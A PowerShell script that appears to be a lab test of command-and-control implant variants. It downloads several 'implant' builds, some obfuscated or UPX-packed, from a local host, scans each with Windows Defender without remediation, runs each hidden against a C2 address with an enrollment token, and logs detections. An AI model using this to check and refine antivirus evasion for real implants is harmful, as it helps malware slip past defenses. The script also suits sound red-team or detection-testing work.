$ErrorActionPreference = "Continue"
$baseUrl = "http://10.0.2.2:18081/bin"
$outDir = "C:\C2Test\defender"
New-Item -ItemType Directory -Force -Path $outDir | Out-Null
$mp = "C:\Program Files\Windows Defender\MpCmdRun.exe"
$report = New-Object System.Collections.Generic.List[string]

function Add-Line([string]$line) {
    $report.Add($line)
    Write-Output $line
}

Add-Line "=== DEFENDER STATUS (start) ==="
try {
    Get-MpComputerStatus | Select-Object AMServiceEnabled, RealTimeProtectionEnabled, AntivirusEnabled, AntivirusSignatureVersion, AntivirusSignatureLastUpdated | Format-List | Out-String | Write-Output
} catch { Add-Line "status query failed: $_" }

$variants = @(
    "implant.exe",
    "implant-garbled.exe",
    "implant-garbled-upx.exe",
    "implant-stealth.exe",
    "implant-stealth-upx.exe"
)

foreach ($v in $variants) {
    Add-Line "=== VARIANT: $v ==="
    $dst = Join-Path $outDir $v
    $logPath = Join-Path $outDir ($v + ".log")
    Remove-Item -Force $dst, $logPath -ErrorAction SilentlyContinue
    try {
        Invoke-WebRequest -Uri "$baseUrl/$v" -OutFile $dst -UseBasicParsing -TimeoutSec 60
    } catch {
        Add-Line "copy_error: $($_.Exception.Message)"
    }
    Start-Sleep -Seconds 2
    $exists = Test-Path $dst
    $size = if ($exists) { (Get-Item $dst).Length } else { 0 }
    Add-Line "exists_after_copy=$exists size=$size"

    if ($exists) {
        try {
            $scanOut = (& $mp -Scan -ScanType 3 -File $dst -DisableRemediation 2>&1 | Out-String).Trim()
            $scanExit = $LASTEXITCODE
            Add-Line "scan_exit=$scanExit"
            Add-Line ("scan_output=" + ($scanOut -replace "`r?`n", " | "))
        } catch {
            Add-Line "scan_error: $($_.Exception.Message)"
        }
        Start-Sleep -Seconds 1
        Add-Line "exists_after_scan=$(Test-Path $dst)"
        if (Test-Path $dst) {
            $proc = Start-Process -FilePath $dst -ArgumentList @("-once", "-c2", "https://10.0.2.2:8443", "-token", "enr_test", "-log", $logPath) -PassThru -WindowStyle Hidden
            $exited = $true
            try { Wait-Process -Id $proc.Id -Timeout 25 -ErrorAction Stop } catch { $exited = $false }
            if (-not $exited) { Stop-Process -Id $proc.Id -Force -ErrorAction SilentlyContinue }
            $code = $null
            if ($exited -and $proc.HasExited) { $code = $proc.ExitCode }
            Add-Line "run_exited=$exited exit_code=$code"
            if (Test-Path $logPath) {
                $logText = (Get-Content $logPath -Raw -ErrorAction SilentlyContinue)
                if ($logText) { Add-Line ("run_log=" + (($logText.Trim()) -replace "`r?`n", " | ")) } else { Add-Line "run_log=<empty>" }
            } else {
                Add-Line "run_log=<missing>"
            }
        }
    }

    try {
        $threats = Get-MpThreat -ErrorAction SilentlyContinue | Select-Object -First 5
        if ($threats) {
            foreach ($t in $threats) { Add-Line "threat id=$($t.ThreatID) name=$($t.ThreatName) severity=$($t.SeverityID) active=$($t.IsActive)" }
        } else {
            Add-Line "threat=none"
        }
        $detections = Get-MpThreatDetection -ErrorAction SilentlyContinue | Sort-Object InitialDetectionTime -Descending | Select-Object -First 3
        if ($detections) {
            foreach ($d in $detections) { Add-Line "detection id=$($d.ThreatID) time=$($d.InitialDetectionTime) resources=$($d.Resources -join ';')" }
        }
    } catch { Add-Line "threat query failed: $_" }
}

Add-Line "=== DEFENDER STATUS (end) ==="
try {
    Get-MpComputerStatus | Select-Object AMServiceEnabled, RealTimeProtectionEnabled, AntivirusSignatureVersion | Format-List | Out-String | Write-Output
} catch {}
Add-Line "DEFENDER_TEST_DONE"

$report | Set-Content -Path "C:\C2Test\defender-result.txt" -Encoding UTF8
